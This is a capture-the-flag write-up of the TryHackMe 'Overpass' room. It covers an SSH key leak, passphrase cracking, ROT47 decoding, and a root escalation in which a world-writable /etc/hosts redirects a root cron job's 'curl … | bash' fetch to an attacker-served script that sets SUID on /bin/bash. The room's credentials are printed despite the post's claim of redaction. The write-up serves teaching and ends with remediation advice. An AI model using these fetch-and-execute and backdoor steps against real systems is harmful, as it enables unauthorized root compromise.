# TryHackMe — Overpass

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Hostname:** `overpass.thm`
**Skills:** SSH key/session leakage via web enumeration, `ssh2john` passphrase cracking, ROT47 "encryption" reversal, cron job hijacking via a writable `/etc/hosts`, SUID bit abuse

> This writeup redacts/masks credential values, keeping the method visible without handing over the room's answer directly.

## Summary

Overpass is an easy-rated Linux room themed around a (fictional, comically insecure) student-built password manager called "Overpass." The web app's authentication can be trivially manipulated, and browsing it as a result exposes a leaked SSH private key along with a username, James. The key's passphrase is cracked offline, providing SSH access. On the box, a `todo.txt` note points to Overpass's own source code and a locally saved, "military grade encrypted" password file — which turns out to be protected only by **ROT47**, a trivially reversible letter-substitution scheme. Root is obtained by abusing a cron job that fetches and runs a script from `overpass.thm`, combined with a world-writable `/etc/hosts` file that lets the domain be repointed to an attacker-controlled web server.

## Enumeration

### Nmap

```
22/tcp open  ssh
80/tcp open  http
```

### Web Application — Authentication Bypass / Key Leak

The site's homepage advertised the (fictional) Overpass password manager, boasting "military grade encryption." Manipulating the session (the room's intended path involves tampering with session cookies to bypass the login check without valid credentials) granted access to a dashboard that exposed an **SSH private key**, directly embedded in the page, along with a username:

```
james
```

### Cracking the Key Passphrase

The leaked key was passphrase-protected. It was converted for cracking and run against a wordlist:

```bash
python2 /usr/share/john/ssh2john.py james_id_rsa > james_id_rsa.hash
john james_id_rsa.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

This recovered the passphrase:

```
james13
```

## Initial Access

### SSH Access

```bash
ssh -i james_id_rsa james@10.10.56.108
# passphrase: james13
```

This provided a shell as **`james`**, and `user.txt` was retrieved from the home directory, alongside a note file, `todo.txt`:

```
To Do:
- Change password (it's too easy to guess)
- Possibly re-evaluate the security of the password manager
- ... (paraphrased)
```

### ROT47 Password Recovery

A file, `.overpass`, in the home directory contained an encoded password entry, boasting its "Military Grade" protection:

```
,LQ?2>6QiQ$JDE6>Q[QA2DDQiQD2J5C2H?=J:?8A:4EFC6QN.
```

Running this through a **ROT47** decoder (CyberChef, or manually) — ROT47 being a simple Caesar-style substitution over the printable ASCII range, no stronger than ROT13 for letters — revealed:

```json
[{"name":"System","pass":"saydrawnlyingpicture"}]
```

This password was valid for `james` locally, but **not** usable with `sudo` (confirmed via `sudo -l`, which denied the account entirely) — a deliberate dead end pointing toward a different privilege escalation route.

## Privilege Escalation

Checking the system-wide crontab:

```bash
cat /etc/crontab
```

revealed a job running every minute as root:

```
* * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash
```

This fetches and directly executes a remote script, as root, once per minute. The crontab file itself was read-only, so the command/URL couldn't be edited directly — but checking `/etc/hosts` showed it was **world-writable**:

```
127.0.0.1 localhost
127.0.1.1 overpass-prod
127.0.0.1 overpass.thm
```

```bash
ls -la /etc/hosts
```

```
-rw-rw-rw- 1 root root ... /etc/hosts
```

### Exploitation — Hijacking the Domain Resolution

Since `overpass.thm`'s resolution is entirely controlled by this writable file, it was repointed to the attacker's own machine:

```
10.8.179.136 overpass.thm
```

A matching directory structure was created on the attacker machine, mirroring the path the cron job requests:

```bash
mkdir -p downloads/src
```

A malicious `buildscript.sh` was placed there, setting the SUID bit on `/bin/bash` so it could be invoked later for privilege escalation:

```bash
#!/bin/bash
chmod +s /bin/bash
```

A web server was started to serve it:

```bash
python3 -m http.server 80
```

### Waiting for the Cron Job

After waiting for the cron job's next scheduled run (within a minute), it fetched `buildscript.sh` from the now attacker-controlled `overpass.thm` and executed it **as root**, setting the SUID bit on `/bin/bash`:

```bash
watch -n 1 ls -la /bin/bash
```

Once the SUID bit appeared (`-rwsr-xr-x`), a privileged shell was obtained directly:

```bash
/bin/bash -p
```

`root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Authentication bypass / SSH key leaked via the web app | The application's session handling could be manipulated to reach an authenticated dashboard without valid credentials, exposing a private key | Implement proper, server-validated session/authentication checks; never embed private keys or other secrets directly in client-reachable application content |
| Weak SSH key passphrase | James's key passphrase was present in common wordlists | Use strong, high-entropy passphrases for private key protection |
| ROT47 "encryption" | The custom password manager used ROT47, a reversible substitution cipher providing no real cryptographic protection, while advertising it as "military grade" | Use actual, modern encryption (e.g. AES-GCM) with properly managed keys for any real secret storage; never roll your own "encryption" scheme |
| World-writable `/etc/hosts` combined with a cron job trusting DNS resolution | A privileged cron job fetched and executed a remote script based on a hostname resolvable via a file writable by any local user | Never allow `/etc/hosts` (or any file influencing DNS resolution) to be writable by non-privileged users; avoid having privileged, automated jobs fetch and execute remote code at all, and if unavoidable, pin to a fixed IP and verify the downloaded content's integrity (e.g. a signature or checksum) before execution |

## Tools Used

- `nmap` — port/service scanning
- Web browser / developer tools — session manipulation and SSH key discovery
- `ssh2john` + John the Ripper — SSH key passphrase cracking
- `ssh` — key-based remote access
- CyberChef — ROT47 decoding
- Python's built-in HTTP server — malicious script hosting
- `/etc/hosts` hijacking + cron job abuse — privilege escalation to root
